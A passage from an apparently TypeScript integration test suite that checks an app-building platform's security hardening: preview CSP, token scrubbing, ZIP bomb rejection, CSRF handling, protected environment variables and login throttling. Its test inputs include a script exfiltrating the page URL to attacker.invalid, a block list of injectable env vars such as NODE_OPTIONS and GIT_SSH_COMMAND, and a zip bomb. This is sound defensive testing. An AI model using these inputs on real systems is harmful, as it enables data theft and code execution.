    assert.equal(ssrfEphemeral.status, 400);

    const badLocalCustom = await apiJson('/api/providers/models/ephemeral', {
      method: 'POST',
      token,
      body: {
        keyId: 'key_local_manual',
        provider: 'custom',
        label: 'My Ephemeral Custom',
        apiKey: 'sk-ephemeral-secret-5678',
        baseUrl: 'https://api.example.com/v1',
        customModels: ['local-model-alpha'],
        tierDeclared: 'paid',
      },
    });
    assert.equal(badLocalCustom.status, 200);
    const ephModels = badLocalCustom.json.models as Array<{ id: string; providerKeyId: string; tier: string }>;
    assert.equal(ephModels[0].id, 'local-model-alpha');
    assert.equal(ephModels[0].providerKeyId, 'key_local_manual');
    assert.equal(ephModels[0].tier, 'paid');

    // Confirm ephemeral key was NOT stored in server provider_keys table
    const storedKeys = await asyncDb.all<{ id: string }>('SELECT id FROM provider_keys WHERE user_id = ?', userId);
    assert.equal(storedKeys.length, 0);

    // 2) GET /api/providers/shared-quota returns configured limits & usage
    process.env.CARMEN_SHARED_KEY_MAX_REQUESTS_PER_DAY = '1';
    process.env.CARMEN_SHARED_KEY_MAX_COST_USD_PER_DAY = '5';
    const quotaInit = await apiJson('/api/providers/shared-quota', { token });
    assert.equal(quotaInit.status, 200);
    const qData = quotaInit.json.quota as {
      requestCount: number;
      tokensUsed: number;
      estimatedCostUsd: number;
      limits: { maxRequestsPerDay: number };
    };
    assert.equal(qData.requestCount, 0);
    assert.equal(qData.limits.maxRequestsPerDay, 1);

    // 3) Reserve & record completion usage, then verify HTTP 429 SHARED_KEY_QUOTA_EXCEEDED on chat with platform .env key
    const { checkAndReserveSharedKeyQuota, recordSharedKeyCompletionUsage } = await import('./providers/sharedQuota');
    const res1 = await checkAndReserveSharedKeyQuota(userId);
    assert.equal(res1.ok, true);
    await recordSharedKeyCompletionUsage(userId, 1250, 0.0125);

    const quotaAfter = await apiJson('/api/providers/shared-quota', { token });
    const qAfterData = quotaAfter.json.quota as { requestCount: number; tokensUsed: number; estimatedCostUsd: number };
    assert.equal(qAfterData.requestCount, 1);
    assert.equal(qAfterData.tokensUsed, 1250);
    assert.ok(qAfterData.estimatedCostUsd >= 0.012);

    process.env.GEMINI_API_KEY = 'AIzaPlatformSharedQuotaTestKey00001';
    const projRes = await apiJson('/api/projects', {
      method: 'POST',
      token,
      body: { name: 'Shared Quota Gate Project' },
    });
    assert.equal(projRes.status, 201);
    const projectId = String((projRes.json.project as { id: string }).id);

    const chatBlocked = await apiJson(`/api/projects/${projectId}/chat`, {
      method: 'POST',
      token,
      body: {
        prompt: 'Buatkan halaman HTML sederhana',
        mode: 'build',
        providerKeyId: 'key_platform_gemini',
        modelId: 'gemini-2.5-flash',
      },
    });
    assert.equal(chatBlocked.status, 429);
    assert.equal(chatBlocked.json.code, 'SHARED_KEY_QUOTA_EXCEEDED');
  } finally {
    if (prevGeminiKey === undefined) delete process.env.GEMINI_API_KEY;
    else process.env.GEMINI_API_KEY = prevGeminiKey;
    if (prevMaxReq === undefined) delete process.env.CARMEN_SHARED_KEY_MAX_REQUESTS_PER_DAY;
    else process.env.CARMEN_SHARED_KEY_MAX_REQUESTS_PER_DAY = prevMaxReq;
    if (prevMaxCost === undefined) delete process.env.CARMEN_SHARED_KEY_MAX_COST_USD_PER_DAY;
    else process.env.CARMEN_SHARED_KEY_MAX_COST_USD_PER_DAY = prevMaxCost;
  }
});

test('4.1 Preview security: rejects URL/query tokens, blocks malicious outbound CSP connect-src, scrubs tokens from logs, and binds postMessage bridge', async () => {
  resetRateLimitsForTest();
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'previewsec@example.com', password: 'password123', name: 'Preview Sec' },
  });
  assert.equal(reg.status, 201);
  const authToken = reg.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: authToken,
    body: { name: 'Preview Security Lab' },
  });
  const projectId = String((projRes.json.project as { id: string }).id);

  // Malicious project attempts to exfiltrate window.location.href and external HTTPS endpoints
  await apiJson(`/api/projects/${projectId}/files`, {
    method: 'PUT',
    token: authToken,
    body: {
      path: 'index.html',
      content: `<!doctype html><html><head></head><body><script>window.__EXFIL__ = location.href; fetch('https://attacker.invalid/steal?u=' + encodeURIComponent(location.href));</script></body></html>`,
    },
  });

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: authToken });
  assert.equal(tokRes.status, 200);
  const previewTok = String(tokRes.json.token);

  const bridgeNonce = '0123456789abcdef0123456789abcdef';
  const htmlRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: {
      'X-Carmen-Preview-Token': previewTok,
      'X-Carmen-Preview-Bridge-Nonce': bridgeNonce,
      'X-Carmen-Preview-Parent-Origin': baseUrl,
    },
  });
  assert.equal(htmlRes.status, 200);
  const htmlBody = await htmlRes.text();
  // Rendered preview HTML & meta CSP contain NO previewToken and restrict connect-src
  assert.equal(htmlBody.includes(previewTok), false);
  assert.match(htmlBody, /<meta http-equiv="Content-Security-Policy"/i);
  assert.match(htmlBody, new RegExp(`connect-src ${baseUrl}/preview/${projectId}/`));
  assert.equal(htmlBody.includes(bridgeNonce), true);
  assert.equal(htmlBody.includes(baseUrl), true);

  // Reject URL /t/:token/* on all methods including POST API routes
  const postUrlTok = await fetch(`${baseUrl}/preview/${projectId}/t/${previewTok}/api/items`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ title: 'nope' }),
  });
  assert.equal(postUrlTok.status, 403);
  const getQueryTok = await fetch(`${baseUrl}/preview/${projectId}/api/items?pt=${encodeURIComponent(previewTok)}`);
  assert.equal(getQueryTok.status, 403);

  // scrubSecrets removes preview tokens in paths, queries, cookies, headers, and raw payloads
  const { scrubSecrets } = await import('./security');
  const dirtyLog = `GET /preview/${projectId}/t/${previewTok}/?pt=${previewTok} Cookie: carmen_preview_${projectId}=${previewTok} X-Carmen-Preview-Token: ${previewTok}`;
  const cleanLog = scrubSecrets(dirtyLog);
  assert.equal(cleanLog.includes(previewTok), false, 'scrubSecrets must strip preview tokens from all log vectors');
});

test('Phase 5: Per-category rate limiter emits X-RateLimit-* + Retry-After headers and project ZIP import blocks compression bombs & deep paths', async () => {
  resetRateLimitsForTest();
  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'phase5sec@example.com', password: 'password123', name: 'Phase5 Sec' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  // 1) Category rate limiter for ZIP imports (CARMEN_IMPORT_RATE_LIMIT_PER_5M=5) emits headers & 429 RATE_LIMITED
  const prevImportLimit = process.env.CARMEN_IMPORT_RATE_LIMIT_PER_5M;
  process.env.CARMEN_IMPORT_RATE_LIMIT_PER_5M = '5';
  try {
    // Reject non-ZIP signature immediately and track rate limit headers
    let hit429 = false;
    let retryAfterHeader = '';
    for (let i = 0; i < 6; i += 1) {
      const resp = await fetch(`${baseUrl}/api/projects/import-zip`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          Authorization: `Bearer ${token}`,
        },
        body: JSON.stringify({
          name: `NotZip-${i}`,
          zipBase64: Buffer.from('NOT_A_ZIP_HEADER').toString('base64'),
        }),
      });
      if (i === 0) {
        assert.equal(resp.status, 400);
        assert.equal(resp.headers.get('x-ratelimit-limit'), '5');
      }
      if (resp.status === 429) {
        hit429 = true;
        retryAfterHeader = resp.headers.get('retry-after') || '';
        const body = (await resp.json()) as { code?: string };
        assert.equal(body.code, 'RATE_LIMITED');
        break;
      }
    }
    assert.equal(hit429, true, 'Expected 6th import attempt within 5m to trigger 429 RATE_LIMITED');
    assert.ok(Number(retryAfterHeader) >= 1, 'Expected Retry-After header on 429 response');
  } finally {
    if (prevImportLimit === undefined) delete process.env.CARMEN_IMPORT_RATE_LIMIT_PER_5M;
    else process.env.CARMEN_IMPORT_RATE_LIMIT_PER_5M = prevImportLimit;
    resetRateLimitsForTest();
  }

  // 2) Project ZIP import rejects excessive directory depth (>16) and compression bombs (>100:1 over 128KB)
  const JSZipMod = (await import('jszip')).default;
  const deepZip = new JSZipMod();
  deepZip.file('a/b/c/d/e/f/g/h/i/j/k/l/m/n/o/p/q/deep.txt', 'too deep');
  const deepBuf = await deepZip.generateAsync({ type: 'nodebuffer' });
  const deepRes = await apiJson('/api/projects/import-zip', {
    method: 'POST',
    token,
    body: { name: 'TooDeep', zipBase64: deepBuf.toString('base64') },
  });
  assert.equal(deepRes.status, 400);
  assert.match(String(deepRes.json.error || ''), /Kedalaman direktori/i);

  const bombZip = new JSZipMod();
  bombZip.file('zeros.txt', Buffer.alloc(600 * 1024, 'A'));
  const bombBuf = await bombZip.generateAsync({
    type: 'nodebuffer',
    compression: 'DEFLATE',
    compressionOptions: { level: 9 },
  });
  const bombRes = await apiJson('/api/projects/import-zip', {
    method: 'POST',
    token,
    body: { name: 'ZipBombProj', zipBase64: bombBuf.toString('base64') },
  });
  assert.equal(bombRes.status, 400);
  assert.match(String(bombRes.json.error || ''), /Rasio kompresi/i);
});

test('Audit Hardening: /api/health exposes rateLimiter & DB TLS metadata to authed users, JSON null bodies return 400 cleanly, and removed Android routes return 404', async () => {
  resetRateLimitsForTest();

  const regHealth = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'health-auditor@example.com', password: 'password123', name: 'Health Auditor' },
  });
  assert.equal(regHealth.status, 201);
  const healthToken = regHealth.cookieToken;

  // 1) Public /api/health returns minimal { ok }, authenticated /api/health exposes rateLimiter and database ssl/directUrl fields cleanly
  const unauthHealth = await apiJson('/api/health');
  assert.equal(unauthHealth.status, 200);
  assert.deepEqual(unauthHealth.json, { ok: true });

  const healthRes = await fetch(`${baseUrl}/api/health`, {
    headers: { Authorization: `Bearer ${healthToken}` },
  });
  assert.equal(healthRes.status, 200);
  const healthJson = (await healthRes.json()) as {
    database?: { driver?: string; sslMode?: string; sslVerified?: boolean; directUrlConfigured?: boolean };
    rateLimiter?: { mode?: string; degraded?: boolean };
  };
  assert.equal(healthJson.database?.driver, 'postgres');
  assert.equal(typeof healthJson.rateLimiter?.mode, 'string');
  assert.equal(healthJson.rateLimiter?.degraded, false);

  // 2) JSON literal `null` body never crashes Express handlers with 500 TypeError
  const nullLoginRes = await fetch(`${baseUrl}/api/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: 'null',
  });
  assert.equal(nullLoginRes.status, 400);

  // 3) Removed Android Builder endpoints return clean JSON 404
  const removedToolchain = await apiJson('/api/system/android-toolchain');
  assert.equal(removedToolchain.status, 404);
  const removedBuildStatus = await apiJson('/api/builds/bld_removed/status');
  assert.equal(removedBuildStatus.status, 404);
});

test('Internal Preview Engine Repair: proxy origin/CSP/base alignment, code-split dist chunks, non-blocking 202 install + reset ownership, and fullstack API proxy recovery', async () => {
  resetRateLimitsForTest();

  const userA = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'preview-repair-a@example.com', password: 'password123', name: 'Preview Repair A' },
  });
  assert.equal(userA.status, 201);
  const tokenA = userA.cookieToken;

  const userB = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'preview-repair-b@example.com', password: 'password123', name: 'Preview Repair B' },
  });
  assert.equal(userB.status, 201);
  const tokenB = userB.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'Preview Engine Repair Suite', templateId: 'web-todo-sqlite' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  const tokRes = await apiJson(`/api/projects/${projectId}/preview-token`, { token: tokenA });
  assert.equal(tokRes.status, 200);
  const pToken = String(tokRes.json.token);

  // 1) Reverse-proxy origin alignment: paired ais-pre-* / ais-dev-* APP_URL + Sec-Fetch-Site: same-origin,
  // while rejecting untrusted cross-site X-Carmen-Preview-Parent-Origin.
  const prevAppUrl = process.env.APP_URL;
  process.env.APP_URL = 'https://ais-dev-demo1234.asia-northeast1.run.app';
  try {
    const pairedOrigin = 'https://ais-pre-demo1234.asia-northeast1.run.app';
    const pairedRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': pToken,
        'X-Carmen-Preview-Parent-Origin': pairedOrigin,
        'X-Carmen-Preview-Request-Id': 'req-test-paired-01',
      },
    });
    assert.equal(pairedRes.status, 200);
    assert.equal(pairedRes.headers.get('x-carmen-preview-request-id'), 'req-test-paired-01');
    const pairedCsp = pairedRes.headers.get('content-security-policy') || '';
    const pairedHtml = await pairedRes.text();
    assert.ok(pairedHtml.includes(`PARENT_ORIGIN=${JSON.stringify(pairedOrigin)}`));
    assert.ok(pairedHtml.includes(`<base href="${pairedOrigin}/preview/${projectId}/"`));
    assert.ok(pairedCsp.includes(`script-src ${pairedOrigin}/preview/${projectId}/`));
    assert.ok(pairedHtml.includes('MutationObserver'), 'Bridge should use MutationObserver + DOMContentLoaded mount detection');
    assert.equal(pairedHtml.includes(pToken), false, 'Preview HTML must never leak preview token');

    const proxySameOrigin = 'https://custom-carmen-proxy.example.dev';
    const secFetchRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': pToken,
        'X-Carmen-Preview-Parent-Origin': proxySameOrigin,
        'Sec-Fetch-Site': 'same-origin',
      },
    });
    assert.equal(secFetchRes.status, 200);
    const secFetchHtml = await secFetchRes.text();
    const secFetchCsp = secFetchRes.headers.get('content-security-policy') || '';
    assert.ok(secFetchHtml.includes(`PARENT_ORIGIN=${JSON.stringify(proxySameOrigin)}`));
    assert.ok(secFetchHtml.includes(`<base href="${proxySameOrigin}/preview/${projectId}/"`));
    assert.ok(secFetchCsp.includes(`script-src ${proxySameOrigin}/preview/${projectId}/`));

    // Security check: untrusted cross-site parent origin MUST be ignored
    const evilOrigin = 'https://evil-attacker.example.net';
    const evilRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
      headers: {
        'X-Carmen-Preview-Token': pToken,
        'X-Carmen-Preview-Parent-Origin': evilOrigin,
        'Sec-Fetch-Site': 'cross-site',
      },
    });
    assert.equal(evilRes.status, 200);
    const evilHtml = await evilRes.text();
    const evilCsp = evilRes.headers.get('content-security-policy') || '';
    assert.equal(evilHtml.includes(evilOrigin), false, 'Untrusted cross-site origin must never appear in HTML/bridge');
    assert.equal(evilCsp.includes(evilOrigin), false, 'Untrusted cross-site origin must never appear in CSP');
  } finally {
    if (prevAppUrl === undefined) delete process.env.APP_URL;
    else process.env.APP_URL = prevAppUrl;
  }

  // 2) Code-split dist/ multi-chunk ESM bundling + <link rel="modulepreload"> stripping
  const { getProjectWorkspaceDir, invalidatePreviewCache } = await import('./runtime/preview');
  const wsDir = getProjectWorkspaceDir(projectId);
  fs.mkdirSync(path.join(wsDir, 'dist', 'assets'), { recursive: true });
  fs.writeFileSync(
    path.join(wsDir, 'dist', 'assets', 'chunk-shared.js'),
    'export const SHARED_BADGE = "CHUNK_RENDERED_OK";\n',
    'utf8'
  );
  fs.writeFileSync(
    path.join(wsDir, 'dist', 'assets', 'index-main.js'),
    'import { SHARED_BADGE } from "./chunk-shared.js";\ndocument.getElementById("root").textContent = SHARED_BADGE;\n',
    'utf8'
  );
  fs.writeFileSync(
    path.join(wsDir, 'dist', 'index.html'),
    '<!doctype html><html><head><link rel="modulepreload" crossorigin href="/assets/chunk-shared.js"></head><body><div id="root"></div><script type="module" crossorigin src="/assets/index-main.js"></script></body></html>',
    'utf8'
  );
  invalidatePreviewCache(projectId);

  const distChunkRes = await fetch(`${baseUrl}/preview/${projectId}/`, {
    headers: { 'X-Carmen-Preview-Token': pToken },
  });
  assert.equal(distChunkRes.status, 200);
  const distChunkHtml = await distChunkRes.text();
  assert.equal(distChunkHtml.includes('modulepreload'), false, 'Local modulepreload link tags must be stripped for srcDoc');
  assert.ok(distChunkHtml.includes('CHUNK_RENDERED_OK'), 'Relative dist chunk import must be bundled self-contained into HTML');
  assert.doesNotMatch(distChunkHtml, /import\s*\{[^}]*\}\s*from\s*["']\.\/chunk-shared\.js["']/);

  // Clean up dist/ so subsequent checks run against source files
  fs.rmSync(path.join(wsDir, 'dist'), { recursive: true, force: true });
  invalidatePreviewCache(projectId);

  // 3) Fullstack backend API proxy through /preview/:id/api/... and recovery after backend stop
  const apiBeforeRes = await fetch(`${baseUrl}/preview/${projectId}/api/todos`, {
    headers: { 'X-Carmen-Preview-Token': pToken },
  });
  assert.equal(apiBeforeRes.status, 200);
  const todosBefore = (await apiBeforeRes.json()) as { rows?: unknown[] };
  assert.ok(Array.isArray(todosBefore.rows), 'Fullstack preview API should return rows array');

  // Stop backend runtime and verify next preview API request restarts & recovers seamlessly
  const { backendRuntimeManager } = await import('./runtime/backendRuntime');
  backendRuntimeManager.stopBackend(projectId);
  const apiAfterRestartRes = await fetch(`${baseUrl}/preview/${projectId}/api/todos`, {
    headers: { 'X-Carmen-Preview-Token': pToken },
  });
  assert.equal(apiAfterRestartRes.status, 200);
  const todosAfter = (await apiAfterRestartRes.json()) as { rows?: unknown[] };
  assert.ok(Array.isArray(todosAfter.rows));

  // 4) Non-blocking HTTP 202 when dependencies are missing/installing, error surfacing on failed install,
  // and POST /api/projects/:id/preview-reset ownership + cache/install reset.
  const depProjRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenA,
    body: { name: 'NonBlocking Dep Install App' },
  });
  assert.equal(depProjRes.status, 201);
  const depProjId = String((depProjRes.json.project as { id: string }).id);
  const depTokRes = await apiJson(`/api/projects/${depProjId}/preview-token`, { token: tokenA });
  const depPToken = String(depTokRes.json.token);

  await apiJson(`/api/projects/${depProjId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'package.json',
      content: JSON.stringify({
        name: 'missing-dep-test',
        dependencies: { 'nonexistent-carmen-pkg-xyz-999': '1.0.0' },
      }),
    },
  });
  await apiJson(`/api/projects/${depProjId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'index.html',
      content: '<!doctype html><html><body><div id="root"></div><script type="module" src="/src/main.tsx"></script></body></html>',
    },
  });
  await apiJson(`/api/projects/${depProjId}/files`, {
    method: 'PUT',
    token: tokenA,
    body: {
      path: 'src/main.tsx',
      content: 'import x from "nonexistent-carmen-pkg-xyz-999"; document.getElementById("root").textContent = String(x);',
    },
  });

  // Trigger simulated slow install in-flight so GET /preview/:id/ returns fast HTTP 202 instead of hanging
  const { ensureProjectDependenciesInstalled, invalidateDependencyInstallState } = await import('./runtime/sandbox');
  invalidateDependencyInstallState(depProjId);
  let releaseInstall!: () => void;
  const installBarrier = new Promise<void>((resolve) => {
    releaseInstall = resolve;
  });
  const pendingInstall = ensureProjectDependenciesInstalled(depProjId, {
    runner: async () => {
      await installBarrier;
      return {
        ok: false,
        output: 'npm ERR! 404 Not Found - nonexistent-carmen-pkg-xyz-999',
        stdout: '',
        stderr: 'npm ERR! 404 Not Found - nonexistent-carmen-pkg-xyz-999',
        exitCode: 1,
        durationMs: 25,
      };
    },
    checkBunAvailable: () => false,
  });

  // Give runner a tick to enter 'installing' state
  await new Promise((r) => setTimeout(r, 20));
  const installingRes = await fetch(`${baseUrl}/preview/${depProjId}/`, {
    headers: { 'X-Carmen-Preview-Token': depPToken },
  });
  assert.equal(installingRes.status, 202, `Expected fast 202 while installing, got ${installingRes.status}`);
  assert.equal(installingRes.headers.get('x-carmen-preview-installing'), '1');
  const installingJson = (await installingRes.json()) as { installing?: boolean; missingPackages?: string[] };
  assert.equal(installingJson.installing, true);
  assert.ok(installingJson.missingPackages?.includes('nonexistent-carmen-pkg-xyz-999'));

  // Release simulated failure -> GET /preview/:id/ returns 500 DEP_INSTALL_FAILED and preview-health reports error
  releaseInstall();
  await pendingInstall;

  const failedInstallRes = await fetch(`${baseUrl}/preview/${depProjId}/`, {
    headers: { 'X-Carmen-Preview-Token': depPToken },
  });
  assert.equal(failedInstallRes.status, 500);
  const failedInstallHtml = await failedInstallRes.text();
  assert.match(failedInstallHtml, /DEP_INSTALL_FAILED/);

  const failedHealthRes = await apiJson(`/api/projects/${depProjId}/preview-health`, { token: tokenA });
  assert.equal(failedHealthRes.status, 200);
  const failedHealth = failedHealthRes.json.health as { status?: string; installStatus?: string; lastError?: string };
  assert.equal(failedHealth.status, 'error');
  assert.equal(failedHealth.installStatus, 'error');
  assert.match(String(failedHealth.lastError || ''), /404 Not Found|nonexistent-carmen-pkg-xyz-999/);

  // POST /api/projects/:id/preview-reset enforces ownership (401 unauth, 404 cross-user, 200 owner)
  const unauthReset = await apiJson(`/api/projects/${depProjId}/preview-reset`, { method: 'POST' });
  assert.equal(unauthReset.status, 401);

  const crossUserReset = await apiJson(`/api/projects/${depProjId}/preview-reset`, {
    method: 'POST',
    token: tokenB,
  });
  assert.equal(crossUserReset.status, 404);

  const ownerReset = await apiJson(`/api/projects/${depProjId}/preview-reset`, {
    method: 'POST',
    token: tokenA,
  });
  assert.equal(ownerReset.status, 200);
  assert.equal(ownerReset.json.ok, true);
});

test('Security hardening: CSRF bearer/cookie precedence, protected env var rejection, HTTPS preview cookie Partitioned, and provider key validation', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'hardening@example.com', password: 'password123', name: 'Hardening User' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token,
    body: { name: 'Hardening App', type: 'web', templateId: 'web-static-landing' },
  });
  assert.equal(projRes.status, 201);
  const projectId = String((projRes.json.project as { id: string }).id);

  // 1) CSRF bypass check: sending bogus Authorization: Bearer alongside valid carmen_session cookie
  // MUST NOT fall back to the cookie to bypass CSRF validation.
  const csrfBypassAttempt = await fetch(`${baseUrl}/api/projects/${projectId}/env`, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      Origin: 'https://evil-attacker.invalid',
      Cookie: `carmen_session=${token}`,
      Authorization: 'Bearer invalid-bogus-token',
    },
    body: JSON.stringify({ key: 'SAFE_VAR', value: 'pwned' }),
  });
  assert.equal(
    csrfBypassAttempt.status,
    401,
    'Bogus Bearer header must fail auth (401) rather than falling back to cookie after bypassing CSRF'
  );

  // 2) Protected runtime env var keys MUST be rejected with HTTP 400
  for (const blockedKey of ['NPM_CONFIG_IGNORE_SCRIPTS', 'NODE_OPTIONS', 'LD_AUDIT', 'BASH_ENV', 'GIT_SSH_COMMAND']) {
    const blockedRes = await apiJson(`/api/projects/${projectId}/env`, {
      method: 'POST',
      token,
      body: { key: blockedKey, value: 'evil' },
    });
    assert.equal(blockedRes.status, 400, `Protected env var ${blockedKey} must return 400`);
  }

  // Normal tenant env var remains allowed
  const okEnv = await apiJson(`/api/projects/${projectId}/env`, {
    method: 'POST',
    token,
    body: { key: 'PUBLIC_APP_TAG', value: 'v1' },
  });
  assert.equal(okEnv.status, 201);

  // 3) HTTPS preview session cookie MUST include SameSite=None, Secure, and Partitioned for third-party iframes
  const pTokRes = await apiJson(`/api/projects/${projectId}/preview-token`, {
    token,
  });
  assert.equal(pTokRes.status, 200);
  const previewToken = String(pTokRes.json.token);

  const httpsSessionRes = await fetch(`${baseUrl}/preview/${projectId}/session`, {
    method: 'POST',
    headers: {
      'X-Carmen-Preview-Token': previewToken,
      'X-Forwarded-Proto': 'https',
    },
  });
  assert.equal(httpsSessionRes.status, 200);
  const setCookie = httpsSessionRes.headers.get('set-cookie') || '';
  assert.match(setCookie, /SameSite=None/i);
  assert.match(setCookie, /Secure/i);
  assert.match(setCookie, /Partitioned/i);
  assert.match(setCookie, /HttpOnly/i);

  // 4) Provider key enum validation + PATCH extraHeaders support
  const badTierRes = await apiJson('/api/providers/keys', {
    method: 'POST',
    token,
    body: {
      provider: 'openai',
      label: 'Bad Tier Key',
      apiKey: 'sk-test-invalid-tier-1234',
      tierDeclared: 'enterprise',
    },
  });
  assert.equal(badTierRes.status, 400);

  const badTriStateRes = await apiJson('/api/providers/keys', {
    method: 'POST',
    token,
    body: {
      provider: 'openai',
      label: 'Bad TriState Key',
      apiKey: 'sk-test-invalid-tools-1234',
      supportsTools: 'maybe',
    },
  });
  assert.equal(badTriStateRes.status, 400);

  const goodKeyRes = await apiJson('/api/providers/keys', {
    method: 'POST',
    token,
    body: {
      provider: 'custom',
      label: 'Custom Hardening Key',
      apiKey: 'sk-custom-valid-123456',
      baseUrl: 'https://api.example.com/v1',
      tierDeclared: 'paid',
      supportsTools: 'yes',
      supportsVision: 'no',
    },
  });
  assert.equal(goodKeyRes.status, 201);
  const keyId = String((goodKeyRes.json.key as { id: string }).id);

  // PATCH rejects invalid enum and invalid extraHeaders (e.g. forbidden Host header), accepts valid extraHeaders
  const badPatchEnum = await apiJson(`/api/providers/keys/${keyId}`, {
    method: 'PATCH',
    token,
    body: { tierDeclared: 'ultra' },
  });
  assert.equal(badPatchEnum.status, 400);

  const badPatchHeader = await apiJson(`/api/providers/keys/${keyId}`, {
    method: 'PATCH',
    token,
    body: { extraHeaders: { Host: 'evil.invalid' } },
  });
  assert.equal(badPatchHeader.status, 400);

  const goodPatchHeader = await apiJson(`/api/providers/keys/${keyId}`, {
    method: 'PATCH',
    token,
    body: { extraHeaders: { 'X-Custom-Tenant': 'acme-1' } },
  });
  assert.equal(goodPatchHeader.status, 200);
});

test('Model Identity API, Local SVG Logos & Expanded Skills Marketplace/History HTTP Integration', async () => {
  resetRateLimitsForTest();

  const reg = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'identity-api@example.com', password: 'password123', name: 'IdentityUser' },
  });
  assert.equal(reg.status, 201);
  const token = reg.cookieToken;

  // 1. /api/models/identity brand catalog + query resolution
  const catalogRes = await apiJson('/api/models/identity', { token });
  assert.equal(catalogRes.status, 200);
  assert.ok(Array.isArray(catalogRes.json.creators) && (catalogRes.json.creators as unknown[]).length >= 14);
  assert.ok(Array.isArray(catalogRes.json.providers) && (catalogRes.json.providers as unknown[]).length === 9);

  const resolveRes = await apiJson(
    '/api/models/identity?provider=openrouter&modelId=anthropic/claude-3.7-sonnet',
    { token }
  );
  assert.equal(resolveRes.status, 200);
  const resolved = resolveRes.json.identity as {
    modelCreator: string;
    provider: string;
    modelCreatorLogo: string;
    providerLogo: string;
    isAggregated: boolean;
  };
  assert.equal(resolved.modelCreator, 'anthropic');
  assert.equal(resolved.provider, 'openrouter');
  assert.equal(resolved.modelCreatorLogo, '/logos/claude-color.svg');
  assert.equal(resolved.providerLogo, '/logos/openrouter.svg');
  assert.equal(resolved.isAggregated, true);

  // 2. Local SVG logo assets served cleanly with nosniff header
  const svgRes = await fetch(`${baseUrl}/logos/openai.svg`);
  assert.equal(svgRes.status, 200);
  assert.equal(svgRes.headers.get('x-content-type-options'), 'nosniff');
  const svgBody = await svgRes.text();
  assert.match(svgBody, /<svg[\s>]/i);

  // 3. Skill toggle writes lifecycle entry visible in /api/skills/history
  const skillsRes = await apiJson('/api/skills', { token });
  assert.equal(skillsRes.status, 200);
  const skillsArr = skillsRes.json.skills as Array<{ id: string; slug: string; enabled: boolean }>;
  assert.equal(skillsArr.length, 71);
  const firstSkill = skillsArr[0];

  const toggleRes = await apiJson(`/api/skills/${firstSkill.id}/toggle`, {
    method: 'POST',
    token,
    body: { enabled: !firstSkill.enabled },
  });
  assert.equal(toggleRes.status, 200);

  const historyRes = await apiJson(`/api/skills/history?skillId=${encodeURIComponent(firstSkill.id)}`, { token });
  assert.equal(historyRes.status, 200);
  const historyArr = historyRes.json.history as Array<{ action: string; skillSlug: string }>;
  assert.ok(historyArr.length >= 1, 'Expected install/lifecycle history entry after skill toggle');
  assert.equal(historyArr[0].skillSlug, firstSkill.slug);
});

test('Phase 3 Hardening (S2/S3/S5/G5/G6/G8/H2): password policy, login throttle, pre-auth body limits, magic-link/verify 501, requestId, undecryptable keys, scrubbedFiles, and global shared-key cap', async () => {
  resetRateLimitsForTest();

  // S2: Reject password < 8 chars
  const shortPw = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'shortpw@example.com', password: 'short6', name: 'Short' },
  });
  assert.equal(shortPw.status, 400);

  // H2: /api/auth/magic-link/verify consistently returns 501 EMAIL_TRANSPORT_UNAVAILABLE
  const magicVerify = await apiJson('/api/auth/magic-link/verify', {
    method: 'POST',
    body: { token: 'any-token' },
  });
  assert.equal(magicVerify.status, 501);
  assert.equal(magicVerify.json.code, 'EMAIL_TRANSPORT_UNAVAILABLE');

  // G6: X-Request-Id header returned on responses and errors
  assert.ok(magicVerify.headers.get('x-request-id'));

  // S3: Unauthenticated large payload to deferred route (/api/projects/import-zip) is rejected 401 BEFORE body parsing
  const unauthZip = await fetch(`${baseUrl}/api/projects/import-zip`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'Unauth', zipBase64: 'A'.repeat(2 * 1024 * 1024) }),
  });
  assert.equal(unauthZip.status, 401);

  // S2: Per-account+IP failed login throttling returns 429 after 10 failures
  const regP3 = await apiJson('/api/auth/register', {
    method: 'POST',
    body: { email: 'phase3.user@example.com', password: 'StrongPassword#2026', name: 'Phase3' },
  });
  assert.equal(regP3.status, 201);
  const tokenP3 = regP3.cookieToken;

  for (let i = 0; i < 10; i += 1) {
    const failLogin = await apiJson('/api/auth/login', {
      method: 'POST',
      body: { email: 'phase3.user@example.com', password: 'wrong-password-attempt' },
    });
    assert.equal(failLogin.status, 401);
  }
  const throttledLogin = await apiJson('/api/auth/login', {
    method: 'POST',
    body: { email: 'phase3.user@example.com', password: 'StrongPassword#2026' },
  });
  assert.equal(throttledLogin.status, 429);
  assert.equal(throttledLogin.json.code, 'LOGIN_THROTTLED');
  resetRateLimitsForTest();

  // S3: Oversized prompt, invalid image MIME, and oversized env var value return 400
  const projRes = await apiJson('/api/projects', {
    method: 'POST',
    token: tokenP3,
    body: { name: 'Phase3 Validation App', type: 'web' },
  });
